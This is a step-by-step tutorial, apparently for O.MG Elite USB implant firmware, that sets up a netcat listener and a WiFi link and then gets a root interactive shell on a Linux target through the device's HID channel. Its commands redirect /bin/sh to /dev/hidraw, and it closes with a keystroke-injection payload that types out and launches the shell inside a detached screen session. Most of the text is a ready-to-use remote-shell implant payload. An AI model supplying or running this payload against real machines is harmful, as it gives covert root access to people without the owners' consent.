# HIDX StealthLink - Linux Interactive Shell

- [HIDX StealthLink - Linux Interactive Shell](#hidx-stealthlink---linux-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Configure Catcher Server](#2-configure-catcher-server)
  - [3. Configure O.MG Device](#3-configure-omg-device)
    - [Configure HIDX](#configure-hidx)
    - [Configure WiFi](#configure-wifi)
  - [4. Testing on Target Host](#4-testing-on-target-host)
  - [5. Connecting to the Shell](#5-connecting-to-the-shell)
  - [6. Automating with a Stage 1 Payload](#6-automating-with-a-stage-1-payload)

## 1. Getting Started
What you will need:
- A Linux "Catcher" server running `nc`.
- A Linux "Target" host.
- A O.MG Elite Device running the the latest v3 Firmware.
- A Wireless Network accessible to both the O.MG Device and Linux "Catcher" server.

![image](https://github.com/O-MG/O.MG-Firmware/assets/68128502/9a8e1360-07b7-4320-ac05-a4054022877f)

## 2. Configure Catcher Server
- Please ensure that you have a Linux server with `nc` installed, and connected to your network.
  This will serve as our "Catcher" server.
  You will need to have a minimal understanding of Linux and the Terminal.
- Please note the IP Address of your Linux server, as you will need this later in [Step 3]((#3-configure-omg-device)).
  You can get this via the command: 
  `ip addr list`
- Verify that your Linux server has nc installed, via the command: 
  `nc --version`
- If your Linux server does not yet have nc installed, you may be able to install it via the command: 
  `sudo apt install -y netcat-traditional`
  
  (Note: If this does not work, please review how to install software on your choice of Linux distribution. Alternative package that can be installed on most distros is `nc`, subsitute `nc` with `ncat` if that is needed.)
- You may now start the server, via the command: 
  
  `nc -kvl 0.0.0.0 1234`
- You should now see the following message to show the server has started: 
  
  `Listening on 0.0.0.0:1234`
- Later in Step 3, after the O.MG Device connects to your "Catcher" server, you should one of the two following messages:
  
  `Connection from 192.168.2.24:53856.`
  
  *or*

  `Connection received on 192.168.2.24 53856`
  
  Either message indicate a successful connection. 

## 3. Configure O.MG Device
Please ensure that you have an O.MG Elite Device running the the latest v3 Firmware. If you are not sure, please update your O.MG Device via the [WebFlasher](https://o-mg.github.io/WebFlasher/).

Connect to the WebUI of the O.MG Elite device, and click on the About button in the header bar of the page and ensure you see "Elite" in the about page.

### Configure HIDX 

First, you should configure your `HIDX Settings`.

Within the O.MG WebUI Header Bar, click on the Settings button, and then the USB button beneath.

Within the section: `HIDX Settings`:
- Enter the Linux "Catcher" server IP Address obtained in `Step 2`
- Enter the Server Port Number: `1234`
- Click on the `HIDX AutoStart on Boot` button
- Click `Change Settings`

<img width="269" alt="omg-webui-settings-usb" src="https://github.com/O-MG/O.MG-Firmware/assets/68128502/8031c583-02f2-4680-b4b0-1f6614949156">

### Configure WiFi

You should configure your O.MG Device to connect via Station Mode to your Wireless Network.
- Within the Settings Menu, click on the NET button.
- Change the WiFi Mode to Station.
- Enter your Wireless Network's SSID and Password.
- Click "Change Settings"

<img width="269" alt="omg-webui-settings-net" src="https://github.com/O-MG/O.MG-Firmware/assets/68128502/30444d30-d21c-4efb-b1ef-862f06a3331b">

Your O.MG Device will now reboot, and will attempt to join your Wireless Network. At this point, on the Linux "Catcher" server, you should see a message in your Terminal similar to this:

`Client connected from: 192.168.1.151:9134`


## 4. Testing on Target Host
For this step, we will manually setup the Target Host to get a feel for how everything should work. Later, we will automate this process with a payload. 

For this tutorial we'll be using Ubuntu 22.04, all actions need to be preformed as `root`.

- Open Terminal
- If not already logged in as root do `sudo -i`
- Find the HID Device on Linux
  In order to find the HID device run the following command:
 
  ```bash
  dmesg|grep -i "D3C0:D34D" |grep hiddev|grep hidraw|tail -n1|sed -e "s/.*hidraw/hidraw/g" -e "s/:.*//g"
  ```
(_Note: You must know the Vendor ID and Product ID. This command utilizes the default Vendor and Product IDs. Adjust if needed._)  

If successful, this should result in something similar to the output below:
  ```
  hidraw3
  ```
Use this endpoint in the next step...

- Launch the shell with the correct endpoint:
  
```bash
 /bin/sh -i < /dev/hidraw3 > /dev/hidraw3 2>&1
```

This will not return any messages if successful. Now, your Linux device has initiated a Remote Shell via the O.MG Device over USB, and can be accessed by returning to the Linux "Catcher" server.


## 5. Connecting to the Shell
Go back to the Linux "Catcher" server, and the terminal window.

You should now see the following:
```bash
Connection received on 192.168.2.24 53856
#
```

You can now enter a command within this Terminal window, and it will execute on the Linux target host.

```bash
# whoami
root
```

## 6. Automating with a Stage 1 Payload

We can turn the separate commands into a simple function expanded out for verbosity:

```bash
launchstshell(){
	RSHELL="/bin/dash"
	HIDDEV=$(dmesg|grep -i "D3C0:D34D" |grep hiddev|grep hidraw|tail -n1|sed -e "s/.*hidraw/hidraw/g" -e "s/:.*//g")
	if [ ! -z "$HIDDEV" ]; then
		echo "launching shell on /dev/$HIDDEV"
		$RSHELL -c "$RSHELL -i < /dev/$HIDDEV > /dev/$HIDDEV 2>&1"
	else 
		echo "Unable to launch shell, no known device"
	fi
}
```

This can be then converted into a simple payload. Running as a root user from either a Display Manager (GUI) or TTY (Console) will launch the shell:

```bash
STRINGLN_BLOCK
screen
launchshell(){
RSHELL="/bin/dash"
HIDDEV=$(dmesg|grep -i "D3C0:D34D" |grep hiddev|grep hidraw|tail -n1|sed -e "s/.*hidraw/hidraw/g" -e "s/:.*//g")
    if [ ! -z "$HIDDEV" ]; then
        echo "launching shell on /dev/$HIDDEV"
        $RSHELL -c "$RSHELL -i < /dev/$HIDDEV > /dev/$HIDDEV 2>&1"
    else
        echo "Unable to launch shell, no known device"
    fi
}
launchshell
END_STRINGLN
CTRL a
DELAY 250
CTRL d
```

